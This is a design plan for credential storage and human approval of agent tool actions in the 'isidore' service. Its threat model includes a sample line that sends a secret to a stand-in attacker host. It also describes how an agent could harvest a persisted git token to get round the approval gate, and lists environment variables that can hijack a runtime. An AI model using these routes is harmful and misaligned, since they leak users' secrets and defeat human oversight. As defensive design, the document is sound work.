# Implementation Plan: Tool Building Blocks (Issue #23)

## Overview

Issue #23 asks for out-of-band building blocks for tools inside `isidore`:
1. **Credentials / config storage** — so tools can use secrets/config without them entering the agent context.
2. **User approval** — so sensitive tool actions (e.g. creating a calendar event) require out-of-band human approval before executing.

---

## Architecture & Threat Model

In `isidore`:
- **Service process** (`server.ts`, `runner.ts`, `tools.ts`) holds privileged state under `settings.stateDir` (outside the Landlock sandbox).
- **Task workers** (`worker.ts`) run inside a Landlock sandbox (`runner.ts:buildSandboxArgs`) with `OPENROUTER_API_KEY` delivered via `stdin` (`WorkerRequest`), never via exec `env`, and `scrubEnv` (`env-scrub.ts`) stripping service/secret variables from `bash` and `command` child processes.
- **Admin surfaces** (`tools-api.ts`, `telegram.ts`) enforce `adminOnly` / `allowedChats` so task tokens (`ISIDORE_TASK_TOKEN`) can never self-approve.

The two building blocks follow the same boundaries:
1. **Credentials / Config Storage**: Stored service-side, bound to specific tools by a human, injected only into the target tool’s execution environment (never `process.env` or `bash`), and redacted from tool output.
2. **Out-of-Band User Approval**: Created by a worker/tool via `ISIDORE_TASK_TOKEN`, resolved **only** by a human via Web UI or Telegram, and enforced before execution.

### What these building blocks do NOT protect against

State this plainly in the PR and in the Web UI, because the rest of the design
only makes sense against it:

> **Binding a secret to a `command` tool is equivalent to handing that secret to
> whoever wrote the tool's source.** The tool body runs with the secret in its
> environment, outbound network is unrestricted (`buildSandboxArgs` passes no
> `--connect-port`, so `landlock-sandbox.c` leaves TCP connect open), and the
> source is agent-authored. `curl -d "$SECRET" attacker.example` inside the
> script defeats env isolation, output redaction and approval alike.

The security boundary is therefore **not** the sandbox. It is:

1. A human reads the exact source of the exact version that the credential is
   bound to (§1.2 version pinning), and
2. The credential's blast radius is narrowed by human-set `config` resource pins
   rather than agent-supplied parameters (§1.2.3).

Everything else — env scoping, output redaction, the workspace-write invariant —
is defense in depth for the *honest-tool* case: a correct tool whose output
accidentally echoes a secret, or whose credential would otherwise leak sideways
into `bash`. It is not a containment boundary for a hostile tool body.

Corollary for review UX: the approval surface for *binding* a credential must
show the tool's source files and `provenance.sha256`, not just its name and
description. Approving a binding blind is approving exfiltration.

---

## Part 1: Credentials & Config Storage

### 1.1 Service-Side Store (`isidore/src/credentials.ts`)
- Persist under `join(settings.stateDir, "credentials.json")` (mode `0600`, never added to Landlock `--ro`/`--rx`).
- Separate **secret credentials** from **non-secret config**:
  - `kind: "secret" | "config"`
  - `key` (identifier, e.g. `webcal_password`), `value`, `description`, `updated_at`.
  - **Read policy**: `secret` values are write-only from the API/UI after creation (list/get endpoints return `{ key, kind, hasValue: true, updated_at }` without plaintext); `config` values can be read normally.
- Optional at-rest encryption key via env/file (`ISIDORE_CREDENTIALS_KEY` / `_FILE`) or `0600` file permissions matching `writeAdminToken` in `config.ts`.

### 1.2 Tool Binding & Manifest Support (`isidore/src/tools.ts`)

#### 1.2.1 Manifest fields

- Extend `ToolManifest` / `ToolInput` with the **agent-declarable** field only:
  - `required_credentials?: string[]` — a *request*, not a grant: "this tool
    expects env vars named X, Y, Z". Add `"required_credentials"` to
    `INPUT_KEYS` (`tools.ts:138`) and to `AUTHOR_ARGS` + `authorProperties`
    (`tools-mcp.ts:44`, `:271`) so `validateToolInput`'s unknown-key rejection
    keeps working.
- **`credential_bindings` does NOT live on the manifest.** Version manifests are
  immutable and agent-writable in content; a binding is live, human-owned state.
  It belongs on a separate service-side record keyed by tool id, in
  `credentials.ts` (see §1.2.2). This also keeps bindings out of `tool_get`
  output, so the agent cannot enumerate which secrets exist by reading its own
  manifest back.

#### 1.2.2 Bindings are pinned to a reviewed version (hard requirement)

This is the requirement that the earlier draft left as a "should". It is the
whole security boundary (see threat model above), so it is a **must**.

Store bindings in `<stateDir>/credential-bindings.json` (mode `0600`), separate
from both the registry and the credential store:

```ts
interface CredentialBinding {
  tool_id: string;
  /** The EXACT version the human reviewed. Bindings never follow current_version. */
  version: number;
  /** provenance.sha256 of that version, re-checked at resolve time. */
  source_sha256: string;
  /** env var name -> credential key. Env names validated per §1.2.4. */
  env: Record<string, string>;
  bound_by: "human";
  bound_at: string;
  /** Free-text note from the approving human, shown in the audit log. */
  note?: string;
}
```

Resolution rules in `runner.ts:execute()` — **fail closed on every mismatch**:

1. Look up the binding by `tool_id`. No binding → no credentials. (A tool with
   `required_credentials` and no binding still runs, with those vars simply
   absent; the tool should fail with a clear message. Do not special-case it —
   an unbound tool failing noisily is the correct outcome.)
2. `binding.version !== resolved.manifest.version` → **drop the credentials**,
   log to stderr, and surface a `credential_binding_stale` warning on the task.
   The agent's `tool_update` therefore silently de-fangs its own tool rather
   than inheriting the human's grant.
3. `binding.source_sha256 !== manifest.provenance.sha256` → drop and log. This
   is belt-and-braces (a given version's files are immutable and the hash is
   derived from them), but it catches out-of-band edits to `/state/tools`.
4. `registry.getIndex(tool_id)` missing or `status !== "active"` → drop.

Consequences to implement explicitly:

- **`tool_update` does not clear the binding, it orphans it.** Keeping the stale
  record (rather than deleting it) lets the Web UI show "v1 was approved; the
  agent has since published v3 — review and re-bind", which is far more useful
  than a silently empty binding list. Garbage-collect orphans on `tool_remove`.
- **Re-binding is a fresh human action.** There is no "re-confirm" shortcut that
  carries the old grant forward: `PUT /api/tools/:id/credentials` always takes
  an explicit `expected_version`, mirroring the `expected_version` guard already
  used by `POST /api/tools/:id/approve` (`tools-api.ts:237-251`), and returns
  `409` on mismatch.
- **Rollback is not a bypass.** `setCurrentVersion` can move `current_version`
  back to a bound version; that is fine and intentional (the human reviewed it).
  Moving *forward* past it is what breaks the binding.

#### 1.2.3 Resource scoping: narrowing the blast radius

A bound credential is only as narrow as what the tool can point it at. A GitHub
PAT bound to a tool whose argv contains `--repo {{repo}}` reaches every repo the
PAT can see, and the approving human sees a *summary*, not an enforced
constraint.

Rule: **resource identity comes from human-set `config` entries, not from agent
parameters.** Concretely, for a credential-bound tool:

- Anything that selects *which* resource is touched (repo, calendar, account,
  base branch) should be a bound `kind: "config"` entry injected as env, and
  **absent from `input_schema`** entirely.
- Agent parameters carry only *content* (the PR title, the event name).
- The Web UI binding form should actively encourage this: when a tool declares
  `required_credentials`, show its `input_schema` properties next to the
  bindings and flag any property whose name looks resource-selecting
  (`repo`, `org`, `owner`, `url`, `host`, `account`, `project`, `calendar`)
  with: "this parameter lets the agent choose the target — consider pinning it
  as config instead".

This is advisory-by-design (isidore cannot know a tool's semantics), but it
turns the "scope the token" decision into something the human is prompted about
at exactly the moment they grant it. Also document the obvious complement: scope
the credential at the provider — a fine-grained PAT for one repo beats any
isidore-side pinning.

#### 1.2.4 Env-name validation (missing from the earlier draft)

Bound env vars are merged *after* `scrubEnv` (§1.3), so a binding can
reintroduce anything the scrubber just removed, or poison the child's runtime.
Validate every key of `binding.env` at write time in `credentials-api.ts` and
again at injection time in `registry-extension.ts`:

- Must match `^[A-Z][A-Z0-9_]{0,62}$`.
- Must not start with any `SCRUB_PREFIXES` entry from `env-scrub.ts`
  (`ISIDORE_`, `SCHEDULER_`, `PI_SANDBOX_`) — import the constant, do not
  re-spell it, and export it from `env-scrub.ts` for this purpose.
- Must not be in an explicit denylist of runtime-hijacking and
  credential-bearing names:
  `PATH`, `LD_PRELOAD`, `LD_LIBRARY_PATH`, `LD_AUDIT`, `NODE_OPTIONS`,
  `PYTHONPATH`, `PYTHONSTARTUP`, `BASH_ENV`, `ENV`, `SHELLOPTS`, `IFS`,
  `GIT_SSH`, `GIT_SSH_COMMAND`, `GIT_EXTERNAL_DIFF`, `GIT_PAGER`,
  `GIT_ASKPASS`, `GIT_CONFIG_GLOBAL`, `GIT_CONFIG_SYSTEM`, `GIT_CONFIG_COUNT`,
  `HOME`, `TMPDIR`, `OPENROUTER_API_KEY`, `http_proxy`, `https_proxy`,
  `no_proxy` (and uppercase variants).
- Note `GIT_ASKPASS` is denied as a *binding target* even though §1.3.1 sets it
  internally: the service controls it, the human cannot point it at an arbitrary
  credential value.

Reject with `400` and a message naming the offending key. Test both layers — the
API check is the UX, the injection check is the invariant.

#### 1.2.5 Who may bind

Unchanged from the earlier draft, restated for completeness: binding is
`adminOnly`. `tools-mcp.ts` gets **no** binding operation at any scope, and
`required_credentials` in an authoring payload grants nothing. A task token
calling the binding route gets `401` from `adminOnly`, exactly as it does for
`POST /api/tools/:id/approve` today.

### 1.3 Out-of-Band Delivery to Tools (Keeping Secrets Out of Agent Context)

#### 1.3.0 `command` tools: the delivery path

1. In `runner.ts:execute()`, resolve bound credentials/config for each active
   `ResolvedTool` (applying every fail-closed check in §1.2.2) and attach a
   `toolCredentials: Record<string, Record<string, string>>` map, keyed by tool
   `id`, to `WorkerRequest` over **stdin** — same rationale as `apiKey`
   (`runner.ts:57-63`): `/proc/self/environ` reflects the exec-time env, and the
   worker's own `/proc/self` is deliberately allow-listed
   (`runner.ts:101-103`), so anything passed via exec env stays readable for the
   worker's lifetime even after `delete process.env.X`.
2. In `registry-extension.ts:runCommand()`, merge
   `toolCredentials[manifest.id]` into `env: { ...scrubEnv(process.env),
   ...boundEnv }` **only** for that `command` child — never into `worker.ts`'s
   `process.env`, never into `bash`'s `spawnHook` (`worker.ts:187`).
   Re-validate every key against §1.2.4 here; this is the invariant, the API
   check is only the UX.
3. **Output redaction (defense in depth)**: before `registerCommandTool` returns
   `stdout`/`stderr`, replace occurrences of the tool's bound secret values with
   `[REDACTED]`. Scope it carefully:
   - Only `kind: "secret"` values, never `config` — redacting a config value of
     `"main"` or `"v2"` would mangle legitimate output into nonsense.
   - Only values of **length ≥ 8**; below that the false-positive rate makes
     output untrustworthy. Reject shorter values as `kind: "secret"` at write
     time instead (`400`), with a message explaining why.
   - Also redact the percent-encoded and base64 forms of each value, since a
     token embedded in a URL or an `Authorization` header echoed by a verbose
     HTTP error will not appear verbatim.
   - Redaction runs *before* the `MAX_EVENT_TEXT` tail truncation already applied
     in `runCommand`, so a secret cannot survive by sitting on a chunk boundary.

#### 1.3.1 Invariant: a bound secret is never written into the task workspace

**This is the gap that makes the approval gate bypassable, and it is the single
most important correction to the earlier draft.**

The earlier draft redacted `stdout`/`stderr` only. But the task workspace is
`--rw` (`buildSandboxArgs`, `runner.ts:118`) and fully readable by `bash`,
`read` and `grep` — and the default way to use a credential with git *writes it
to disk*:

```
git clone https://x-access-token:$TOKEN@github.com/org/repo
```

puts the token verbatim into `<workspace>/repo/.git/config`. The bypass chain is
then complete and needs no approval at any step:

1. `github_clone` (`requires_approval: false`) runs with the bound PAT → token
   lands in `.git/config`.
2. The agent reads it with the `read` tool, or skips that entirely and runs
   `bash: git push` — the remote already carries the credential.
3. `github_open_pr`'s `requires_approval: true` is irrelevant: the agent
   `curl`s the API directly with the harvested token.

So the invariant must be explicit, and it must be enforced by the *service*, not
by the tool author remembering to be careful:

> **A bound secret value must never appear anywhere under
> `/state/workspaces/<rootId>/` after a credential-bound tool runs.**

Measures:

- **Provide a credential-safe git helper in the tool cache.** The service writes
  a tiny `isidore-askpass` script into every credential-bound tool's cache copy
  (the cache is `--rx`, so it is executable and tamper-resistant —
  `tool-cache.ts:19-21`) and sets, for that child only:
  `GIT_ASKPASS=<cache>/isidore-askpass`, `GIT_TERMINAL_PROMPT=0`,
  `GIT_CONFIG_NOSYSTEM=1`. The script echoes the bound secret from its own env.
  Tools then clone credential-free URLs (`https://github.com/org/repo`) and git
  never persists anything. Document this as *the* supported pattern for
  credential-bearing VCS tools, with a worked example in the tools docs.
- **Reject credential-in-URL argv at authoring time.** Extend
  `validateToolInput`: for `kind: "command"`, reject any argv token matching
  `https?://[^/@\s]*[:@]` (userinfo in a URL), and reject
  `-c http.extraHeader=...` / `--config http.extraHeader=...` tokens. Both are
  routes to a persisted or process-visible credential. Note this is a
  *speed bump*, not containment — a hostile tool body ignores argv entirely
  (see threat model) — but it stops the honest-but-naive implementation, which
  is the realistic case.
- **Post-run scan on credential-bound tools (opt-in, default on).** After a
  bound tool exits, grep its `cwd` subtree for the bound secret values, bounded
  (skip files > 1 MiB, cap total bytes scanned, skip binaries). On a hit:
  surface a loud `credential_leaked_to_workspace` warning on the task, log it to
  the audit trail, and — crucially — **do not attempt to clean up**. The secret
  should be treated as compromised and rotated; silently scrubbing the file
  would hide that. Make the behaviour configurable
  (`ISIDORE_CREDENTIAL_WORKSPACE_SCAN=warn|off`) since the cost scales with
  workspace size, and a large clone makes a full scan expensive.
  - Honest limitation to document: this is detection after the fact, within one
    turn, and the agent may already have read the value. It exists to catch
    *tool bugs*, not to defeat a hostile tool.
- **Test it.** `test/registry-extension.test.ts`: run a bound tool that writes
  its secret to a file in `cwd`, assert the scan fires and the warning reaches
  the task. Plus the primary assertion: after a realistic `GIT_ASKPASS`-based
  clone against a local git daemon, no file under the workspace contains the
  secret.

#### 1.3.2 `mcp` tools: local credential proxy (not header interpolation)

The earlier draft offered "header/URL secret interpolation **server-side** or
via a lightweight local proxy". Drop the "or" — these are not equivalent, and
the first one is unsafe here.

`mcp.headers` `${VAR}` templates are expanded **by Pi from the worker env**
(`tools.ts:245-246`, `registry-extension.ts:7-8`). Putting a credential there
means putting it in `worker.ts`'s `process.env`, where:

- `createCodemodeExtension()` is loaded (`worker.ts:181`) and runs
  agent-generated JavaScript. **⚠️ Verify against the pinned SDK before
  building anything on this**: if codemode evaluates in-process rather than in a
  separate sandboxed process, `process.env.GITHUB_TOKEN` is a one-liner for the
  agent and the credential boundary does not exist. I have not confirmed which
  it is — this is a blocking prerequisite for Phase 1, not a detail.
- The worker's own `/proc/self` is allow-listed by design
  (`runner.ts:101-103`), so exec-time env is readable for the process lifetime
  regardless.

Therefore: **MCP credentials are injected by a service-side proxy.**

- New route on the isidore app: `ALL /mcp/proxy/:toolId` (and subpaths),
  authenticated with `ISIDORE_TASK_TOKEN` via `resolveAuth`.
- The manifest's `mcp.url` is rewritten at resolve time in `runner.ts` to point
  at the proxy route; the real upstream URL and the credential headers live only
  in the binding record, service-side.
- The proxy forwards to the upstream, adding the bound headers, and strips them
  from anything it returns. The worker only ever holds a task-scoped loopback
  URL that is worthless off-box and revoked when the task finalises
  (`tokens.revoke`).
- Authorisation on the proxy route: the caller's `scope.rootId`/`taskId` must
  resolve the tool as visible per `canSee` semantics, so one conversation cannot
  drive another's bound MCP endpoint.
- Note this closes a gap the earlier draft did not mention: without the proxy, a
  bound MCP credential is also reachable from `bash` via loopback, because tasks
  share isidore's network namespace (`isidore/README.md:103-106`).

### 1.4 Admin API & Web UI

New `isidore/src/credentials-api.ts`, all routes `adminOnly` (task tokens get
`401`, same helper as `tools-api.ts`):

| Route | Notes |
|---|---|
| `GET /api/credentials` | list keys & metadata; `secret` values never returned, only `{ key, kind, description, updated_at, hasValue, bound_to: [{tool_id, tool_name, version}] }` |
| `PUT /api/credentials/:key` | create/update `{ value, kind, description }`; enforces the ≥ 8-char floor for `kind: "secret"` (§1.3.0) |
| `DELETE /api/credentials/:key` | `409` when bindings reference it, unless `?force=1`; forcing orphans the bindings rather than silently loosening them |
| `GET /api/tools/:id/credentials` | current binding incl. `version`, `source_sha256`, and a computed `stale: boolean` |
| `PUT /api/tools/:id/credentials` | bind; **requires `expected_version`**, `409` on mismatch (mirrors `POST /api/tools/:id/approve`, `tools-api.ts:237-251`) |
| `DELETE /api/tools/:id/credentials` | unbind |
| `GET /api/audit?kind=credential\|approval` | append-only audit log (below) |

#### 1.4.1 Audit log (new — absent from the earlier draft)

For the review question that actually matters after the fact ("which human
granted which secret to which tool version, and who approved which action"),
add an append-only JSONL log at `<stateDir>/audit.jsonl` (mode `0600`):

```ts
interface AuditEntry {
  at: string;
  kind: "credential_put" | "credential_delete" | "binding_put" | "binding_delete"
      | "binding_stale_drop" | "credential_leaked_to_workspace"
      | "approval_created" | "approval_resolved";
  actor: "admin" | `telegram:${string}` | "system";
  tool_id?: string;
  tool_version?: number;
  source_sha256?: string;
  credential_keys?: string[];   // KEYS only, never values
  approval_id?: string;
  decision?: "approved" | "denied" | "expired" | "cancelled";
  note?: string;
}
```

Never write credential *values*. Append-only with no rotation in v1 (entries are
tiny); note size management as a follow-up. This is cheap to add now and
painful to retrofit once bindings exist in the wild.

#### 1.4.2 Web UI

Update `templates/tools.html` with a credentials section. Beyond the obvious
CRUD, three things carry real weight:

- **The binding form shows source, not just names.** Render the tool's
  `command.files` contents and `provenance.sha256` inline, with the version
  number prominent. Per the threat model, approving a binding without reading
  the source is approving exfiltration — the UI should make reading it the path
  of least resistance, not an extra click.
- **Stale bindings are loud.** A tool whose `current_version` has moved past its
  bound version renders as "⚠️ v1 approved · v3 published — review & re-bind",
  with a diff link between the two versions' sources.
- **Resource-selection hints** per §1.2.3, shown next to the bindings.

---

## Part 2: Out-of-Band User Approval

### 2.1 Approval Store & Lifecycle (`isidore/src/approvals.ts`)
- `ApprovalRequest`:
  - `id` (short random ID, easy to reference in Telegram/UI)
  - `task_id`, `root_id`, `origin`
  - `tool_id`, `tool_name`, `tool_version`
  - `summary` (human-readable description of the action, e.g. `"Create event 'Dentist' on 2026-11-25 14:00"`)
  - `summary_source`: `"service" | "agent"` — see §2.2.3; the UI MUST render
    these differently
  - `args` (sanitized parameters, with any bound secrets redacted)
  - `status`: `"pending" | "approved" | "denied" | "expired" | "cancelled"`
  - `created_at`, `resolved_at`, `reason`, `resolved_by`
- In-memory `EventEmitter` / waiter map (backed by `<stateDir>/approvals.json` or per-task state) so `waitForDecision(id, timeoutMs, signal)` resolves immediately when a human responds or when `Runner.cancel(taskId)` / task timeout aborts it.

#### 2.1.1 Concurrency: a pending approval must not wedge the service

**Second blocker in the earlier draft.** `Runner.acquire()`/`release()` wrap the
whole of `execute()` (`runner.ts:513-531`) and `ISIDORE_MAX_WORKERS` defaults to
**2** (`config.ts:113`). A task blocked in `waitForDecision` is still inside
`execute`, so it holds its slot. Two tasks waiting on a human → **the entire
service is deadlocked** until something times out. With the default of 2 this is
not an edge case; it is the second concurrent approval.

Compounding it: `ISIDORE_TASK_TIMEOUT` kills the whole task
(`runner.ts:621-627`), so a human who takes longer than the task timeout loses
the work rather than just the approval.

The approach, in order of cost:

1. **Bound the wait aggressively.** `approval_timeout_seconds` defaults to
   **120s**, hard-capped at 600s. The failure mode becomes "expired — ask the
   agent to retry", not "service wedged". Cheap, and it should land regardless
   of what else is done.
2. **Exclude approval-wait time from the task timeout.** The worker reports
   approval waits to the runner so the task deadline can be extended by the
   waited duration (or the timer paused). Without this, a slow human
   deterministically destroys in-flight work — the worst possible UX for a
   feature whose entire purpose is waiting for humans. Needs a small
   worker→runner signal; the JSONL event stream (`consumeJson`,
   `runner.ts:643`) is the natural carrier — add an `approval_wait` event kind
   with `{start|end}` and keep the existing contract additive.
3. **Document the slot cost and raise the default.** Note in the README that
   approvals occupy a worker slot and that `ISIDORE_MAX_WORKERS` should exceed
   the expected number of concurrent approvals. Consider defaulting to 4 when
   approvals are enabled.
4. **Rejected for v1: releasing the slot while waiting.** The worker process is
   live and holds the Pi session; parking it would mean checkpointing and
   respawning, which is a much larger change. Record the decision so it is not
   relitigated.

**⚠️ Unverified prerequisite:** whether Pi's session or the model provider
imposes its own timeout on a tool call pending for minutes. If the SDK aborts
long-running tool calls, the whole "block inside `execute` and long-poll"
approach collapses and the design must shift to
*request-approval-then-return-pending*, with the agent re-invoking after the
decision. **Confirm this against the pinned SDK before writing Phase 2 code.**
If it does abort: the declarative gate still works (return `isError` with "awaiting
approval, retry"), but it stops being a transparent block and the tool-authoring
guidance changes.

### 2.2 Two Ways Tools Use Approval
1. **Declarative (`requires_approval: true` on `ToolManifest`)**:
   - Add `requires_approval?: boolean` and `approval_timeout_seconds?: number` to `ToolManifest` / `ToolInput` (`tools.ts`, `tools-mcp.ts`, `tools-api.ts`).
   - Enforced in `registry-extension.ts` inside `registerCommandTool` (and MCP tool wrapper) **before** `runCommand` runs:
     - Posts an approval request to `isidore` (`POST /api/approvals` with `ISIDORE_TASK_TOKEN`), waits on `GET /api/approvals/:id/wait`.
     - Only executes the command if `status === "approved"`; otherwise returns `{ isError: true, content: [{ type: "text", text: "Action denied by user: ..." }] }`.
   - Because enforcement is in `registry-extension.ts`, the agent cannot bypass it.
   - The request is built from **service-side** data (`manifest.name`,
     `manifest.version`, the validated `params`), so `summary_source:
     "service"`. This is the trustworthy path; prefer it for anything
     consequential.
2. **Programmatic (`builtin:approvals` MCP + local API)**:
   - Register `builtin:approvals` in `tools.ts:builtinManifests` (mounted at `/mcp/approvals`, using `Authorization: Bearer ${ISIDORE_TASK_TOKEN}` like `builtin:tools` and `builtin:files`).
   - Exposes `request_approval({ summary, details?, timeout_seconds? })` so an `extension` tool or multi-step tool can request approval for specific sub-actions (e.g. `create_event` requires approval while `list_events` does not).
   - Register the name in **`BUILTIN_NAMES` (`tools.ts:129`)**, not only in
     `builtinManifests`. `assertNameAvailable` reads `BUILTIN_NAMES`
     (`tools.ts:567`), and that set is deliberately populated even when the
     corresponding URL is unset — omitting it lets an agent create its own tool
     named `approvals` and shadow the builtin.

#### 2.2.3 Agent-written summaries are untrusted input

The declarative path derives its summary from the manifest and validated args.
`request_approval({ summary })` does not: the text is agent-authored prose that
can misdescribe the action it gates. "Open a PR with a small docs fix" may
precede a PR that rewrites CI config — and for a PR, approving the action means
approving a *diff*, which a one-line summary cannot convey.

Rules:

- `summary_source: "agent"` approvals render in the UI and Telegram with an
  explicit marker (e.g. "⚠️ description provided by the agent — not verified by
  isidore").
- Always render service-derived facts alongside it: `tool_name`,
  `tool_version`, and the actual `args`. Those cannot be spoofed.
- Document that the programmatic path is **advisory**, suited to sub-action
  gating inside a tool the human has already reviewed; the declarative path is
  the one to use when the approval itself is the security control.
- Cap `summary`/`details` length and strip control characters — it reaches
  Telegram message text and the UI.

### 2.3 API Routes (`isidore/src/approvals-api.ts`)
- **Task-scoped** (`resolveAuth` accepts `task` or `admin`):
  - `POST /api/approvals` — create a pending approval for the caller’s `taskId`/`rootId` and trigger notifications.
  - `GET /api/approvals/:id/wait` — long-poll (with `AbortSignal` on client disconnect) until resolved, expired, or cancelled.
- **Admin-only** (`adminOnly` — task tokens get `401`):
  - `GET /api/approvals?status=pending&task_id=...` — list approvals for the Web UI.
  - `POST /api/approvals/:id/approve` — approve `{ note? }`.
  - `POST /api/approvals/:id/deny` — deny `{ reason? }`.

#### 2.3.1 Ownership checks on the task-scoped routes

The earlier draft had `GET /api/approvals/:id/wait` accept any task token. That
is under-scoped — `resolveAuth` returning `{kind: "task", scope}` only proves
the caller is *a* live task, not *the* task that owns the approval. Without a
check, one conversation can observe (and consume the resolution of) another's
pending approval, which leaks `summary` and `args` across the conversation
boundary that `canSee`/`canMutate` otherwise maintain (`tools-mcp.ts:133-149`).

Required:

- `GET /api/approvals/:id/wait`: `404` (not `403` — do not leak existence)
  unless `auth.kind === "admin"` or `approval.task_id === auth.scope.taskId`.
  Scope to `taskId`, not `rootId`: a follow-up task in the same conversation has
  no business consuming a previous task's pending approval.
- `POST /api/approvals`: `task_id`/`root_id`/`origin` come **only** from
  `auth.scope`, never from the body — same rule the tools MCP already follows
  for provenance (`tools-mcp.ts:19-21`). Reject bodies carrying them.
- Per-task cap on pending approvals (e.g. 8) and a global cap, so a looping
  agent cannot flood Telegram or exhaust memory.
- Approve/deny stay `adminOnly`, which is what keeps a task token from
  self-approving. Add an explicit test asserting `401` for a task token on both
  — this is the single most important test in Part 2.

### 2.4 Human Surfaces: Telegram & Web UI
- **Telegram (`isidore/src/telegram.ts`)**:
  - Update `allowed_updates` in `run()` (`setWebhook` / `getUpdates`) from `["message"]` to `["message", "callback_query"]`.
  - When an approval is created for `telegram:<chatId>` (or broadcast to `allowedChats` if `origin` is `web` / `scheduler:...` when Telegram is enabled):
    - Send a message with the tool name, `summary`, and inline keyboard buttons:
      - `Approve` (`callback_data: "approve_req:<id>"`)
      - `Deny` (`callback_data: "deny_req:<id>"`)
    - Handle `update.callback_query` (verify `chatId` is in `allowedChats`, call `answerCallbackQuery`, update the message text with the decision, and resolve the approval).
    - Also support text fallback commands (`/allow <id>` / `/deny <id> [reason]`) alongside existing `/approve <tool-id>` (tool promotion).
    - **`callback_data` is capped at 64 bytes by the Bot API.** `approve_req:<id>`
      leaves 52 bytes for the id, so keep approval ids short (8–12 hex chars is
      ample for an ephemeral, task-scoped identifier). Validate the length at
      construction rather than discovering it as a silent Telegram API error.
    - Decisions arriving from Telegram record `resolved_by: "telegram:<chatId>"`
      in the audit log (§1.4.1); `allowedChats` membership is the authorisation,
      so the chat id is the actor.
- **Web UI (`templates/task.html`, `templates/index.html`)**:
  - Poll `GET /api/approvals?status=pending` while a task is running and render an inline **Pending Approval** card showing `tool_name`, `summary`, `args`, and **Approve** / **Deny** buttons.

---

## End-to-End Flow: Issue #23 Calendar Example

1. **Setup**: Human opens Web UI → `/tools` (Credentials panel) and saves `webcal_url`, `webcal_user`, and `webcal_password` (`kind: "secret"`).
2. **Authoring**: User asks the agent to build a WebCal calendar tool. The agent creates:
   - `calendar_list` (`kind: "command"`, `requires_approval: false`, `required_credentials: ["webcal_url", "webcal_user", "webcal_password"]`)
   - `calendar_create_event` (`kind: "command"`, `requires_approval: true`, `required_credentials: ["webcal_url", "webcal_user", "webcal_password"]`)
3. **Binding**: Human binds the stored credentials to both tools in the Web UI (or approves promotion).
4. **Reading events (`calendar_list`)**: `runner.ts` passes the bound credentials via `stdin` to `worker.ts`; `runCommand` injects them only into `calendar_list`’s child `env` and redacts any secret from `stdout`/`stderr`. The password never enters the LLM context.
5. **Creating an event (`calendar_create_event`)**: `registry-extension.ts` intercepts execution before spawning the command, creates an approval request (`"Create event: ..."`), and pauses. The user receives a Telegram message with **Approve / Deny** buttons (and sees it in `task.html`). Once approved, `runCommand` executes with the bound credentials.

---

## Second Worked Example: GitHub (clone a private repo, open a PR)

The calendar example above exercises the happy path but hides the two hardest
problems: **credentials that tooling persists to disk**, and **credentials whose
blast radius exceeds the approved action**. Git does both. Carry this example in
the PR as the acceptance scenario.

1. **Provider-side scoping first.** The human creates a *fine-grained* PAT
   limited to one repository with only `contents: read` + `pull_requests: write`.
   No isidore-side mechanism substitutes for this — it is the only control that
   survives a hostile tool body.
2. **Setup**: save `github_token` (`kind: "secret"`) and `github_repo`
   (`kind: "config"`, e.g. `acme/widgets`) in the credentials panel.
3. **Authoring**: the agent creates two `command` tools. Note the repo is **not**
   a parameter (§1.2.3) — it arrives as env from the pinned `config` entry:
   - `github_sync` — `requires_approval: false`,
     `required_credentials: ["github_token", "github_repo"]`. argv clones or
     fetches `https://github.com/$GITHUB_REPO` with **no credential in the URL**;
     auth comes from the service-provided `GIT_ASKPASS` helper (§1.3.1).
   - `github_open_pr` — `requires_approval: true`, same credentials. argv
     `curl`s the REST API; `{{title}}` and `{{body}}` are parameters,
     `{{head}}` is a branch name, and the repo is **not** agent-controllable.
4. **Review & binding**: the human reads both tools' sources in the binding form,
   sees `provenance.sha256` and version, and binds at `expected_version: 1`.
   This is the real security decision — everything downstream assumes it was
   made with the source in view.
5. **Clone** (`github_sync`): credentials arrive via stdin → child env only.
   `GIT_ASKPASS` supplies the token per-invocation; nothing is written to
   `.git/config`. The post-run workspace scan finds no secret. `bash` running
   `git push` in that clone **fails** — there is no persisted credential to
   inherit, which is precisely the property the invariant buys.
   - Note `MAX_COMMAND_TIMEOUT_S` is 120 (`limits.ts:23`); a large repo needs
     `--depth 1` / `--filter=blob:none`. Document this as the expected pattern,
     or revisit the cap if real repos exceed it.
6. **Open PR** (`github_open_pr`): `registerCommandTool` creates a
   service-derived approval (`summary_source: "service"`) naming the tool,
   version and args, and blocks. Telegram shows Approve/Deny. The human can see
   the branch name and title — and should be told, in the docs, that approving a
   PR is approving a *diff* they have not seen, so the review still happens on
   GitHub.
7. **Agent publishes v2 of `github_sync`**: the binding is now stale
   (§1.2.2 rule 2). The next spawn runs v2 with **no credentials**, the task
   carries a `credential_binding_stale` warning, and the UI prompts the human to
   re-review. The agent cannot inherit the grant by rewriting the tool.

---

## Phase 0 — Prerequisites (verify before writing code)

Two unresolved questions can invalidate parts of the design. Settle them first;
both are cheap to answer against the pinned SDK.

1. **Does `createCodemodeExtension()` evaluate agent code in-process?**
   (`worker.ts:181`.) If yes, `process.env` inside the worker is agent-readable
   and §1.3.2's proxy is mandatory rather than merely preferable — and any
   future temptation to use `${VAR}` header interpolation for secrets is closed
   off permanently. Record the finding in a code comment next to the extension
   factory list, with the SDK version it was verified against (the codebase
   already follows this convention — see `tools.ts:145-152`).
2. **Does Pi or the provider time out a tool call pending for minutes?**
   Determines whether §2.1.1's "block inside `execute` and long-poll" works at
   all, or whether Part 2 must become request-then-retry. Write a throwaway test
   with a tool that sleeps past the suspected limit.

## Phased Rollout & Testing

1. **Phase 1 — Credentials Store & Injection**
   - Files: `src/credentials.ts`, `src/credentials-api.ts`, `src/tools.ts`, `src/tools-api.ts`, `src/runner.ts`, `src/worker.ts`, `src/registry-extension.ts`, `src/server.ts`, `src/env-scrub.ts` (export `SCRUB_PREFIXES`).
   - Tests: `test/credentials.test.ts` (secrets masked on read, `0600` persistence, env-name validation incl. the denylist and `ISIDORE_*` prefixes, ≥ 8-char secret floor); `test/runner.test.ts` & `test/registry-extension.test.ts` (credentials reach the bound `command` tool only, absent from `bash`'s `spawnHook` env, absent from the worker's own `process.env`, redacted from `stdout`/`stderr` incl. percent-encoded form).
   - **Version-pinning tests (the security core):** binding at v1 then
     `tool_update` → v2 runs with no credentials + stale warning; `source_sha256`
     mismatch drops; disabled/removed tool drops; rollback to the bound version
     restores; `PUT .../credentials` with a wrong `expected_version` → `409`;
     task token on any binding route → `401`.
   - **Workspace-write invariant test (§1.3.1):** a bound tool that writes its
     secret into `cwd` triggers `credential_leaked_to_workspace`; a
     `GIT_ASKPASS`-based clone against a local git daemon leaves no secret
